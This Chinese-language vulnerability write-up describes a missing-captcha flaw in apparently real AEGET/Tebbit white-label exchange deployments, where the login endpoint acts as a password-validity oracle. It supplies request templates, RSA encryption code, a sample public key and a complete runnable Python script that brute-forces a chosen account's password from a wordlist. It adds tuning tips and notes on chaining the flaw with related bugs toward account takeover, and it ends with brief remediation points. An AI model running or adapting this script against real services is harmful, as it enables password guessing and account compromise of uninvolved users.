# AEGET/Tebbit 白标「部分去验证码」弱化部署 → 无验证码口令校验 Oracle

> 归类说明：本条不是「验证码可绕过」，而是**该部署压根没挂验证码**的那一半链路。
> 与同族条目 `aeget-uc-p-register-verifycode-geetest-bypass`（linkdevnetwork，tenant 3，注册/兑换 token 全绕过）
> 和 `aeget-uc-p-reset-second-no-phonecode-any-account-takeover`（reset/second 直接改密）**不是同一件事**：
> 本条目标部署的 register / verify-code / login-second 三处仍有 GeeTest 硬门禁，只有 `reset/first` 与 `login/first` 是裸的。
> 所以本条的价值是：**低成本、零验证码的在线口令审计 + 口令有效性确认 Oracle**，而不是直接接管。

## 0. 一句话结论

`POST /uc/p/login/first` 在未挂 GeeTest 的部署上直接进入口令比对分支，返回：

- 口令正确 → `{"code":-10022,"msg":"<uuid>#<账号>_<租户>","data":"86#<账号>"}`（msg 就是 prefixAuth）
- 口令错误 → `{"code":-1,"msg":"username and password is error"}`
- 解密失败 → `{"code":-1,"msg":"System busy, please try again later"}`

三态互斥且稳定 ⇒ 无需任何验证码即可无限次猜测，且 `-10022` 出现即等于「该口令已被服务端验证通过」。

## 1. 前置条件

1. 目标为 AEGET/Tebbit 系白标站（前端 `/pro/p/app/conf` 可读、`/uc/p/*` 路由存在），且**未挂 fl_js_validator 反爬**（裸 curl 能拿 JSON）。
2. 公共请求头三件套（缺了走错路由 / 404）：
   ```
   platform: web
   version: 1.0.0
   tenantId: <该白标部署的租户号>
   ```
   同一厂商多套白标各自 tenantId 不同，逐个试（已见 1 / 3 / 4）。
3. 密码用目标前端 bundle 里的 RSA 公钥做 **PKCS#1 v1.5** 加密：明文 >117 字节分段，密文段用英文逗号拼接，整体 base64。
4. 只需知道账号（手机号/邮箱），无需登录态、无需短信、无需验证码。

## 2. 判面：三步确认「这个部署是裸的」

### 2.1 login/first 是否要求验证码（决定性一条）

```http
POST /uc/p/login/first HTTP/1.1
Host: TARGET
platform: web
version: 1.0.0
tenantId: 4
Content-Type: application/x-www-form-urlencoded

username=13900000001&telCountryCode=86&password=AAAA
```

| 返回 | 结论 |
|---|---|
| 120B `{"code":-1,"msg":"Verification timeout, click Cancel to fill in the information again on the previous page"}` | 挂了 GeeTest，本条不适用 |
| 62B `{"code":-1,"msg":"username and password is error"}` | **已进入口令校验分支**，Oracle 成立 |

### 2.2 reset/first 是否也裸奔

```http
POST /uc/p/reset/first HTTP/1.1
Host: TARGET
platform: web
version: 1.0.0
tenantId: 4
Content-Type: application/x-www-form-urlencoded

username=13900000001&telCountryCode=86
```

参考回显（成立）：

```json
{"code":-10022,"msg":"e351f9d6-cab6-4753-a687-8ec010e3fe58#13900000001_1","data":"86#13900000001"}
```

判据：`code=-10022` 且 `msg` 形如 `uuid#手机号_租户` = 已直接签发 prefixAuth；若回 `Verification timeout` 则该点为受控。

### 2.3 阴性对照：确认「差异来自口令，不是接口乱返回」

用同一账号、同一加密流程，故意把口令换成错误值再打一次：

- 正确口令 → `-10022` + prefixAuth；
- 错误口令 → `username and password is error`；
- 用**另一把公钥**（同 bundle 里其它部署的 key）或明文口令 → `System busy, please try again later`。

第三种是关键反证：服务端确实用当前部署的 K1 解密，前两种差异来自真实口令比对，不是随机文案。

## 3. 加密实现（与同族条目一致）

```python
from cryptography.hazmat.primitives import serialization
from cryptography.hazmat.primitives.asymmetric import padding
import base64

def load_pub(s):
    s = s.strip()
    if "BEGIN PUBLIC KEY" not in s:
        s = "-----BEGIN PUBLIC KEY-----\n" + s + "\n-----END PUBLIC KEY-----"
    return serialization.load_pem_public_key(s.encode())

def rsa_enc(plain, pub):
    raw = plain.encode()
    parts = [raw[i:i+117] for i in range(0, len(raw), 117)] or [b""]
    return base64.b64encode(
        b",".join(pub.encrypt(p, padding.PKCS1v15()) for p in parts)
    ).decode()
```

参考公钥（本样例部署 K1，**换目标必须从该目标 bundle 现取**）：

```
MIGfMA0GCSqGSIb3DQEBAQUAA4GNADCBiQKBgQCyJdVXw+TvnFnE2ElRmJflkFO20wSjJzS+XV887at9jTKa+EhpSg7aCNgCcFQfCEVpHVKegR4s02+4RH4q+y0gP/yIjAdyKAh16gC9NiM83WpN/PfBCOon55bIJI5G0OBi1I0el+3rpBqtRRzlRfiOXi4C6pmO0ayVmP5rVNASsQIDAQAB
```

## 4. 可直接跑的口令 Oracle 探针

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""AEGET/Tebbit 白标 部分去验证码部署：login/first 无验证码口令校验 Oracle

判读：
  -10022 + msg=uuid#acct_tenant  -> 口令正确（msg 即 prefixAuth）
  -1 "username and password is error"     -> 口令错误（或账号不存在）
  -1 "System busy, please try again later" -> 加密格式/公钥不对（不是口令错）
  -1 "Verification timeout..."             -> 该部署挂了 GeeTest，本条不适用
"""
import argparse, base64, json, sys, time
import requests
from cryptography.hazmat.primitives import serialization
from cryptography.hazmat.primitives.asymmetric import padding

requests.packages.urllib3.disable_warnings()

def load_pub(s):
    s = s.strip()
    if "BEGIN PUBLIC KEY" not in s:
        s = "-----BEGIN PUBLIC KEY-----\n" + s + "\n-----END PUBLIC KEY-----"
    return serialization.load_pem_public_key(s.encode())

def rsa_enc(plain, pub):
    raw = plain.encode()
    parts = [raw[i:i+117] for i in range(0, len(raw), 117)] or [b""]
    return base64.b64encode(b",".join(pub.encrypt(p, padding.PKCS1v15()) for p in parts)).decode()

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", required=True)
    ap.add_argument("--tenant", default="4")
    ap.add_argument("--user", required=True, help="手机号或邮箱")
    ap.add_argument("--country", default="86")
    ap.add_argument("--pubkey-file", required=True)
    ap.add_argument("--dict", required=True)
    ap.add_argument("--interval", type=float, default=1.0)
    a = ap.parse_args()

    base = a.base.rstrip("/")
    pub = load_pub(open(a.pubkey_file).read())
    s = requests.Session()
    hdr = {"platform": "web", "version": "1.0.0", "tenantId": str(a.tenant),
           "Content-Type": "application/x-www-form-urlencoded"}

    # 0) 判面：用一条必然无效的密文，看是否落到 "is error" 分支
    r = s.post(base + "/uc/p/login/first", headers=hdr,
               data={"username": a.user, "telCountryCode": a.country, "password": "AAAA"},
               timeout=20, verify=False)
    stamp = r.text[:200]
    print("[probe]", r.status_code, len(r.content), stamp)
    if "Verification timeout" in stamp:
        print("[!] 该部署 login/first 挂 GeeTest，Oracle 不成立，收工")
        sys.exit(2)

    for i, pw in enumerate([l.rstrip("\n") for l in open(a.dict) if l.strip()], 1):
        r = s.post(base + "/uc/p/login/first", headers=hdr,
                   data={"username": a.user, "telCountryCode": a.country,
                         "password": rsa_enc(pw, pub)}, timeout=20, verify=False)
        try:
            js = r.json()
        except Exception:
            print(i, "non-json", r.status_code, r.text[:120]); time.sleep(a.interval); continue
        code, msg = js.get("code"), str(js.get("msg", ""))
        if code == -10022 and "#" in msg:
            print(f"[HIT] #{i} password={pw!r} prefixAuth={msg}")
            # 下一步：POST /uc/p/login/second {"prefixAuth": msg}
            # 若回 Verification timeout，说明 token 口仍受控（本条上限）
            break
        elif "System busy" in msg:
            print(i, "解密失败，检查公钥/分段/拼接格式"); break
        else:
            print(i, "miss", repr(pw), code)
        time.sleep(a.interval)

if __name__ == "__main__":
    main()
```

## 5. 判据速查

| 现象 | 结论 |
|---|---|
| login/first 裸请求 → `username and password is error` | 未挂 GeeTest，Oracle 成立 |
| login/first 正确口令 → `code:-10022`，msg 是 `uuid#acct_tenant` | 口令已验证通过；msg 即 prefixAuth |
| login/first 换公钥/明文 → `System busy` | 服务端用当前部署 K1 解密，反证前两项可信 |
| reset/first → `-10022` + `uuid#手机号_租户` | 该点也无验证码，可直接发票据 |
| reset/first / register / verify-code / login-second → `Verification timeout` | 这些点仍受 GeeTest 保护，别在这里继续耗包数 |
| 生产主站 login/first 一律 `Verification timeout` | 生产未弱化，本打法只在 dev/白标弱部署生效 |

## 6. 上限与常见失败原因

1. **上限**：即使拿到 `-10022`，`POST /uc/p/login/second`（换 JWT）在本类部署上仍回 `Verification timeout`（伪造 prefixAuth、7 档手机号×租户、web/ANDROID/IOS × judgeToken 9 档全试过，均为 120B 同文案）。
   故本条口径为：**可无验证码验证口令、确认账号，取不到登录态**。想要 token 必须另找 GeeTest 绕过或在挂了裸 register/reset 的同族部署上打（见关联条目）。
2. 缺 `platform/version/tenantId` 头 → 404 / 通用错误，看起来像"接口不存在"。
3. tenantId 与白标部署不符 → 口令正确也报 `is error`，或 reset/first 不回票据；逐租户试。
4. 加密格式错（未分段 / 未逗号拼接 / 未整体 base64 / 公钥取自别的部署）→ 统一落 `System busy` 分支，**不要误判为口令错误**。
5. 目标挂 fl_js_validator 反爬 → 403 / 挑战页 / 空 body，先解决入口。
6. `username and password is error` 同时覆盖"口令错"与"账号不存在"，不要用这一句做账号枚举；`reset/first` 的 `code` 与 `data` 更适合作存在性参考判断。
7. 频控/锁定未在本轮实测范围内（本轮只做了少量样本），批量跑请自定 interval ≥1s，并先用小字典确认一次 `-10022` 路径的真实回显再放量。

## 7. 影响面

- 任意账号（含 KYC/渠道号）可被零验证码在线口令审计，且失败成本极低（无验证码、无短信、无锁定迹象）；
- 一旦命中弱口令，`-10022` 即给出确认性结论，无需再猜；
- 结合同族部署的 reset/register 缺口（关联条目），可把"确认口令"推进为"直接接管"。

## 8. 修复要点

1. `login/first`、`reset/first` 与其余 `/uc/p/*` 保持一致，统一强制 GeeTest/风控校验，服务端回调验证 `judgeToken`，不能只判非空。
2. 口令失败响应统一化（不区分账号不存在/口令错误），并对同一账号+IP 做失败计数、指数退避与锁定。
3. 第二因子出口（login/second）不得仅凭 prefixAuth 签发 JWT，需绑定设备、一次性、限时。
